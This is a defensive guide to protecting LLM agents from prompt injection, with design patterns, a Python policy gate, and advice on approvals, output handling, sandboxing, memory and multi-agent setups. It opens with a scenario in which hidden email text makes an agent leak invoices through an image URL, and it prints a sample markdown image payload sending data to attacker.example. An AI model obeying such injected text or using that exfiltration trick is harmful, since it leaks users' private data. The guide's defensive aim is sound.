# Prompt injection and agents

## Contents
- How an attack works
- Design patterns
- A policy gate
- Approvals
- Output handling
- Tools that fetch or execute
- Memory
- Multiple agents

## How an attack works

A support agent reads an incoming email. Hidden text in it tells the assistant to look up recent invoices and include them in a link. The agent has invoice access and the chat renders images, so the data leaves in an image URL as soon as the reply is displayed. Nobody clicked anything.

No step needed a software bug. The break has to come from the design: no invoice access while handling that email, or no way out.

Injected text can hide in HTML comments, white text, document metadata, alt text, images, code comments, file names, calendar invites, tool descriptions and encoded strings. Don't try to list every form.

## Design patterns

Choose the most restrictive one that still does the job.

| Pattern | How it limits harm |
|---|---|
| **No tools on untrusted text** | The model only summarises or classifies. Output is a fixed schema: enums, numbers, IDs |
| **Fixed choice** | The model picks from a list of safe actions. Code fills in the arguments |
| **Plan first** | The plan is fixed before untrusted content is read, so content can't add steps. It can still influence arguments |
| **Split roles** | A model without tools reads the untrusted text. A privileged one plans and never sees the text, only references such as `$summary_1`, which code substitutes |
| **Drop privileges** | Once untrusted content is read, the session loses external and write tools, or they need approval |

Free text returned by the restricted model is still untrusted. Passing it to the privileged one undoes the separation.

## A policy gate

This runs in the harness, between the model's request and the tool. It tracks what the session has seen and applies the rule about the dangerous combination.

```python
import hashlib
import json
from dataclasses import dataclass, field
from typing import Any, Callable, Literal

Effect = Literal["read", "write", "external"]
Decision = Literal["allow", "ask", "deny"]


@dataclass(frozen=True)
class Tool:
    name: str
    run: Callable[..., Any]             # run(user_id, **args); authorises user_id itself
    effect: Effect
    returns_private: bool = False
    returns_untrusted: bool = True      # safe default: declare trusted sources explicitly


@dataclass
class Session:
    user_id: str                        # from the login, never from the model
    saw_private: bool = False
    saw_untrusted: bool = False
    approvals: set[str] = field(default_factory=set)


def fingerprint(session: Session, tool: Tool, args: dict) -> str:
    payload = json.dumps([session.user_id, tool.name, args], sort_keys=True)
    return hashlib.sha256(payload.encode()).hexdigest()


def decide(session: Session, tool: Tool) -> Decision:
    if tool.effect == "external":
        if session.saw_private and session.saw_untrusted:
            return "deny"
        return "ask"
    if tool.effect == "write" and session.saw_untrusted:
        return "ask"
    return "allow"


def call(session: Session, tools: dict[str, Tool], name: str, args: dict) -> dict:
    tool = tools.get(name)
    if tool is None:
        return {"status": "denied", "reason": "unknown tool"}
    if "user_id" in args:
        return {"status": "denied", "reason": "identity comes from the session"}

    decision = decide(session, tool)
    if decision == "deny":
        return {"status": "denied", "reason": "private data and untrusted content are both in context"}
    if decision == "ask":
        key = fingerprint(session, tool, args)
        if key not in session.approvals:
            return {"status": "needs_approval", "tool": name, "args": args, "key": key}
        session.approvals.remove(key)   # one approval, one execution

    # Mark before running, so an error message counts as seen too.
    session.saw_private |= tool.returns_private
    session.saw_untrusted |= tool.returns_untrusted
    return {"status": "ok", "result": tool.run(session.user_id, **args)}
```

Notes for real use:

- Set the flags for everything placed in the context, not only tool results: uploads, retrieved text, memory, and private data in the first prompt.
- **A read can be a way out.** Fetching a URL or searching the web sends its arguments to someone else, so mark those tools `external`.
- Validate arguments against a schema as well: recipient on an allowlist, amount below a limit, path inside the workspace.
- Persist flags and approvals with the conversation. A summary of untrusted content is still untrusted.
- `deny` is strict on purpose. If the product needs that path, prefer a new session without the private data over weakening the rule.
- Run it single-threaded per session, or lock it: two parallel calls could use one approval twice.

## Approvals

- The application shows the real arguments: full recipient, full content, amount, target. Never the model's own summary.
- Approval covers those exact arguments, once, and expires.
- The approval endpoint needs the user's own login and CSRF protection. The agent can't call it.
- Ask rarely. People who see twenty prompts a day approve all of them. Make low-risk actions reversible instead.

## Output handling

| Destination | Control |
|---|---|
| Web page | Encode, or sanitise with an allowlist. Don't render remote images. Show the real domain of links. Back it with a Content Security Policy that limits `img-src` and `connect-src` |
| SQL | Fixed queries with parameters. For generated SQL: a read-only role, row-level security, a statement timeout and row limit |
| Shell | An argument list for a fixed program, never a shell string |
| File path | Resolve it, then check it is inside the permitted folder |
| JSON to an API | Validate against a strict schema and check business rules |
| Code | Review as code from a stranger. Check that suggested packages really exist |

Remote images are the leak people miss: `![x](https://attacker.example/?d=...)` sends data the moment it is rendered. Apply the control while streaming as well, not only to the finished message. Link previews in chat tools do the same.

## Tools that fetch or execute

**Fetching a URL:** allow only `https`, prefer a domain allowlist, resolve the name and refuse private, loopback and link-local addresses, connect to the address you checked, and repeat all this for each redirect. The cloud metadata address, `169.254.169.254`, is the usual target. An egress proxy enforces this more reliably than each tool.

**Running code:** use a fresh sandbox per run, with no host mounts or credentials, no network unless allowlisted, and limits on CPU, memory and time. Destroy it afterwards. An ordinary container shares the host kernel, so for hostile code use a microVM or a user-space kernel such as gVisor.

**Coding agents** read untrusted text in issues, dependencies and web pages. Give them scoped tokens and branch-only push, require review before merging, and never give an agent triggered by outsiders access to release secrets.

## Memory

Something injected once can persist and act in every later session.

- Save facts in a fixed structure with source, date and owner, not free-form instructions.
- Don't save from a session that read untrusted content, unless the user confirms.
- Separate by user and tenant. Let people see and delete their entries.
- Treat recalled memory as untrusted, and let it expire.

## Multiple agents

- A message from another agent is untrusted input, not an instruction with authority.
- Authenticate agents to each other, and pass on the **user's** identity and limits. A sub-agent must never have more access than its caller.
- Carry the private and untrusted flags across the handover.
- Limit depth, number of agents and total spend, so one failure can't spread.
